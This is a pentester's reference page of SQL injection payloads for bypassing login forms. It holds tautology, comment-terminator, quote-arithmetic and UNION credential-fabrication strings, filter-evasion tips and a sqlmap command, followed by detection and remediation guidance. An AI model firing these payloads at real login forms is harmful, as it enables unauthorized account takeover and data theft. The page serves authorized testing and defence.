# Authentication Bypass Payloads - SQL Injection

A working list of login-form SQL injection strings whose only goal is to make the credential-check query return a row without knowing a password.

> [!warning] Authorized use only
> These payloads log you in as somebody else. Firing them at a login form you do not own or have written authorization to test is unauthorised access. Keep them in a lab or an in-scope engagement.

---

## Overview

A vulnerable login concatenates the submitted username and password straight into a query:

```php
$sql = "SELECT * FROM users WHERE username = '$user' AND password = '$pass'";
```

The application then treats "one or more rows returned" as "credentials correct". Every payload below attacks that single design flaw in one of three ways:

1. **Terminate and comment** — close the string, then comment out the rest of the query so the password test never runs (`admin'--`).
2. **Inject a tautology** — add an `OR` condition that is always true, so the `WHERE` clause matches every row (`' or '1'='1`).
3. **Fabricate a row** — use `UNION SELECT` to return a username and a password hash you control, so the comparison succeeds against data you supplied rather than data in the table.

Reach for this list when you have confirmed a login form (or any authentication-adjacent query — "forgot password", API token lookup, SSO assertion validation) is injectable and you want a short manual set before automating. For finding the injection point in the first place, start at [[Generic-Payloads]]; for the underlying vulnerability and its full exploitation path, see [[SQL-Injection(SQLi)]] and the worked PoC in [[Authentication-Bypass-SQL-Injection]].

> [!note]
> Bypassing the login is the *cheapest* outcome of a SQL injection, not the most severe. If a login form is injectable, the same parameter almost always yields data extraction, file read, and sometimes command execution. Do not stop at the login page — see [[SQL-Injection-Payload-List]].

---

## How to Use

### Choose the right group by guessing the quoting

The payloads are grouped by what they assume about the surrounding SQL. Work through the groups in this order:

| Group | Assumed query fragment | Try when |
|---|---|---|
| Single-quote | `... = '$user'` | Default. The overwhelming majority of PHP/Python/Node string concatenation. |
| Double-quote | `... = "$user"` | The single-quote set produces no error and no change. |
| Parenthesis-wrapped | `... = ('$user')` or `((...))` | You see an "unmatched parenthesis" or "missing right parenthesis" error. |
| Unquoted | `... = $user` | The field is numeric — a user ID, a token ID. |

### Where to put the payload

Try each of these, one at a time:

- **Username field only**, leaving the password blank or arbitrary — this is what `admin'--` is built for.
- **Password field only**, leaving a valid-looking username.
- **Both fields**, when the query concatenates them into separate clauses.

The username field is the higher-value target: a payload there frequently selects *which* account you land in, whereas a payload in the password field usually lands you on whichever row comes first — often, but not always, the administrator.

### Comment-character selection matters

The trailing comment is what discards the `AND password = '...'` remainder. Which one works identifies the back end:

| Comment | Back end |
|---|---|
| `-- ` (two dashes **and a space**) | Standard SQL — MySQL, PostgreSQL, MSSQL, Oracle, SQLite |
| `--` with no space | MSSQL, PostgreSQL, Oracle, SQLite (MySQL requires the space) |
| `#` | MySQL / MariaDB |
| `/*` | MySQL, MSSQL — an unterminated block comment |

> [!tip]
> MySQL requires whitespace after `--`. When `admin'--` fails but `admin'#` works, you are on MySQL. Because a trailing space is invisible and often trimmed in transit, send `admin'-- -` — the trailing `-` guarantees the space survives.

### Encoding and WAF considerations

- URL-encode `#` as `%23` in a query string, or the browser and server will treat it as a fragment and it will never reach the application.
- `+` in a URL-encoded body decodes to a space; encode a literal `+` as `%2B`.
- Where `OR` is filtered, `||` is the concatenation-or operator in Oracle and in MySQL under `PIPES_AS_CONCAT`; where whitespace is filtered, `/**/`, `%09`, `%0a` and parentheses substitute for a space.
- Where the keyword `or` is denylisted case-insensitively, the parenthesis-wrapped and `''='` forms in the "quote-arithmetic" group below need no keyword at all — that is exactly why they are on the list.

### Then automate

Once one payload works, hand the request to `sqlmap` to characterise the full injection rather than hand-testing. Verified on this machine as sqlmap `1.10.6#stable`:

```bash
# Save the login POST from your proxy, then let sqlmap work from the raw request.
sqlmap -r login.req -p username --batch --level=5 --risk=3
```

| Flag | From `sqlmap -hh` |
|---|---|
| `-r REQUESTFILE` | Load HTTP request from a file |
| `-p TESTPARAMETER` | Testable parameter(s) |
| `--batch` | Never ask for user input, use the default behavior |
| `--level=LEVEL` | Level of tests to perform (1-5, default 1) |
| `--risk=RISK` | Risk of tests to perform (1-3, default 1) |
| `--dbms=DBMS` | Force back-end DBMS to provided value |
| `--tamper=TAMPER` | Use given script(s) for tampering injection data |

See [[Sqlmap]] for the full workflow.

---

## Quote-Arithmetic and Empty-String Payloads

The subtlest group, and the one that survives keyword filters. These exploit the fact that in MySQL a string in a numeric/boolean context is coerced, so `'' - ''`, `'' & ''` and `'' ^ ''` all evaluate to `0`, while comparisons against them behave in ways that make the `WHERE` clause true. They contain no `OR`, no `UNION`, and no comment character.

```sql
'-'
' '
'&'
'^'
'*'
' or ''-'
' or '' '
' or ''&'
' or ''^'
' or ''*'
"-"
" "
"&"
"^"
"*"
" or ""-"
" or "" "
" or ""&"
" or ""^"
" or ""*"
```

Enter these in **both** the username and the password field simultaneously — that is the configuration in which the arithmetic forms most often succeed.

---

## Bare Boolean Tautologies

No username prefix. Use when the injectable parameter is not the username itself, or when you want the first row in the table regardless of who it belongs to.

```sql
0' or '0' = '0
1' or '1' = '1
or true--
" or true--
' or true--
") or true--
') or true--
' or 'x'='x
') or ('x')=('x
')) or (('x'))=(('x
" or "x"="x
") or ("x")=("x
")) or (("x"))=(("x
or 1=1
or 1=1--
or 1=1#
or 1=1/*
```

Note the `'x'='x` variants: they are functionally identical to `'1'='1` but avoid the literal digit `1`, which some naive filters match on. The `))`/`((` forms cover queries that wrap the comparison in two layers of parentheses.

---

## Single-Quote Payloads Targeting `admin`

The highest-value group. Each names the account explicitly, so a success lands you in the administrator session rather than whichever row sorts first.

```sql
admin' --
admin' #
admin'/*
admin' or '1'='1
admin' or '1'='1'--
admin' or '1'='1'#
admin' or '1'='1'/*
admin'or 1=1 or ''='
admin' or 1=1
admin' or 1=1--
admin' or 1=1#
admin' or 1=1/*
admin') or ('1'='1
admin') or ('1'='1'--
admin') or ('1'='1'#
admin') or ('1'='1'/*
admin') or '1'='1
admin') or '1'='1'--
admin') or '1'='1'#
admin') or '1'='1'/*
```

Substitute any username you have enumerated for `admin` — `administrator`, `root`, `sa`, `support`, an email address harvested from the site, or a name found via user-enumeration on the "forgot password" flow.

The first three lines are the ones to try first and the ones most likely to work:

```sql
admin' --
admin' #
admin'/*
```

They rewrite the query to `SELECT * FROM users WHERE username = 'admin' --' AND password = '...'`, and the password test is now a comment.

---

## Double-Quote Payloads Targeting `admin`

Identical logic for applications that quote with `"` — common where the back end runs with `ANSI_QUOTES` disabled, and in some ORM string builders.

```sql
admin" --
admin" #
admin"/*
admin" or "1"="1
admin" or "1"="1"--
admin" or "1"="1"#
admin" or "1"="1"/*
admin"or 1=1 or ""="
admin" or 1=1
admin" or 1=1--
admin" or 1=1#
admin" or 1=1/*
admin") or ("1"="1
admin") or ("1"="1"--
admin") or ("1"="1"#
admin") or ("1"="1"/*
admin") or "1"="1
admin") or "1"="1"--
admin") or "1"="1"#
admin") or "1"="1"/*
```

---

## UNION-Based Credential Fabrication

The most interesting payloads on the page, and the ones people skip past. Rather than making the `WHERE` clause true, these force the query to return **a row you invented**.

```sql
1234 ' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055
1234 " AND 1=0 UNION ALL SELECT "admin", "81dc9bdb52d04dc20036dbd8313ed055
```

How it works:

- `AND 1=0` guarantees the *real* half of the query returns zero rows, so the only row in the result set is yours.
- `UNION ALL SELECT 'admin', '<hash>'` supplies a two-column row: a username and a password hash.
- `81dc9bdb52d04dc20036dbd8313ed055` is the **MD5 of the string `1234`** — confirmed locally with `echo -n 1234 | md5sum`. So you submit `1234` in the password field, the application MD5s it, compares against the hash *you injected*, and it matches.

To use these you must first match the column count and column order of the real `SELECT`, and know the password hashing scheme. Substitute a hash of a password you choose:

```bash
# Generate the hash to inject, for an application that stores unsalted MD5.
echo -n 'MyChosenPassword' | md5sum
```

If the application uses bcrypt or Argon2 this technique still works — generate the hash with the same algorithm and inject that string instead. If it uses a per-user salt read from another column, extend the `UNION SELECT` to supply the salt too.

> [!note]
> A working UNION here proves you can control the entire result set, which means you can read arbitrary tables. This is a data-breach finding, not a login-bypass finding, and should be reported as such.

---

## Detection

What these payloads look like from the defender's chair:

- **Failed-login volume with a stable username.** Dozens to hundreds of authentication attempts within seconds, from one IP or one session, frequently against the same account name. Rate-limiting and account lockout are what make this visible.
- **Quote characters in a username field.** `'`, `"`, `--`, `#`, `/*`, `union`, `or 1=1` and `or '1'='1` reaching an authentication parameter are anomalous in essentially every real application. Log the raw submitted username on every failed login — not just the outcome.
- **Database error signatures.** `You have an error in your SQL syntax`, `unterminated quoted string`, `ORA-00933`, `Unclosed quotation mark after the character string` in the application error log, correlated with a login route, is a confirmed injectable form.
- **The successful login is the alert.** Look for a session that authenticates *without* a preceding successful password verification event, or an authentication success whose request body contains a quote character. This is the single highest-fidelity detection available and it requires only that the auth layer log the submitted identifier alongside the outcome.
- **Impossible-account logins.** A `UNION`-fabricated row often produces a session for a user ID that does not exist in the users table, or a session whose profile lookup immediately fails. Alert on authenticated sessions whose principal cannot be resolved.
- **Post-auth behaviour.** A bypassed session usually goes straight for admin routes with no preceding navigation. Sequence anomalies beat payload signatures.

---

## Remediation

Every payload on this page stops working the moment the query stops being built by concatenation. In priority order:

1. **Use parameterised queries with bound values.** The user string becomes a bound parameter, never SQL syntax, and `admin' --` becomes a literal username that simply does not exist. This is the fix; everything below is defence in depth.
2. **Never compare passwords in SQL.** Fetch the row by username alone, then verify the password in application code with a constant-time comparison against a memory-hard hash (`password_verify()` in PHP, `bcrypt`/`argon2` bindings elsewhere). A query that cannot be made to return a row is a query that cannot be bypassed, and this alone defeats both the tautology and the comment groups.
3. **Store passwords with a modern KDF.** Argon2id or bcrypt with a per-user salt. Unsalted MD5 is what makes the `UNION`-fabrication payload a one-liner; a memory-hard KDF with a salt column makes fabricating a matching row far harder and makes an eventual database dump far less useful.
4. **Require exactly one row.** Treat a result set of two or more rows as a hard authentication failure and an alertable event. A tautology returns the whole users table; refusing to accept it costs nothing.
5. **Validate the identifier's shape.** Usernames are `[A-Za-z0-9._-]{3,32}` or a valid email address. Reject anything else at the edge, before the query is composed.
6. **Use a least-privileged database account.** The web account needs `SELECT` on the users table, not `FILE`, not `information_schema` breadth, and not DDL. This does not stop the bypass but it caps what the tester or attacker can do next.
7. **Return a single generic failure message**, add rate-limiting and progressive delays per source and per account, and log the raw identifier server-side. Generic errors remove the oracle; logging preserves your ability to detect.

---

## Secure Example

```php
<?php
// Fetch by identifier only — the password is never part of the SQL.
$stmt = $pdo->prepare('SELECT id, username, password_hash FROM users WHERE username = ?');
$stmt->execute([$username]);
$rows = $stmt->fetchAll(PDO::FETCH_ASSOC);

// A tautology would return every row; refuse anything but exactly one.
if (count($rows) !== 1) {
    error_log('auth: non-unique result for identifier ' . json_encode($username));
    fail_generic();
}

// Constant-time verification against a memory-hard hash, in application code.
if (!password_verify($password, $rows[0]['password_hash'])) {
    fail_generic();
}

session_regenerate_id(true);
$_SESSION['uid'] = $rows[0]['id'];
```

With `?` bound as a parameter, `admin' --` is looked up as the literal 9-character username `admin' --`, matches nothing, and the login fails.

---

## References

- OWASP SQL Injection Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html>
- OWASP Authentication Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html>
- OWASP Password Storage Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html>
- PortSwigger Web Security Academy — SQL injection — <https://portswigger.net/web-security/sql-injection>
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command — <https://cwe.mitre.org/data/definitions/89.html>
- CWE-287: Improper Authentication — <https://cwe.mitre.org/data/definitions/287.html>
- sqlmap project — <https://sqlmap.org/>

---

## Related
- [[Authentication-Bypass-SQL-Injection]] — the vulnerable login PoC these payloads target.
- [[SQL-Injection(SQLi)]] — the underlying vulnerability class and full exploitation path.
- [[SQL-Injection-Payload-List]] — the broader SQLi payload reference for going past the login.
- [[Authentication-Testing]] — the wider auth-bypass testing methodology.
- [[Generic-Payloads]] — metacharacter probes for finding the injection point first.
- [[Sqlmap]] — automating detection and exploitation once one payload lands.
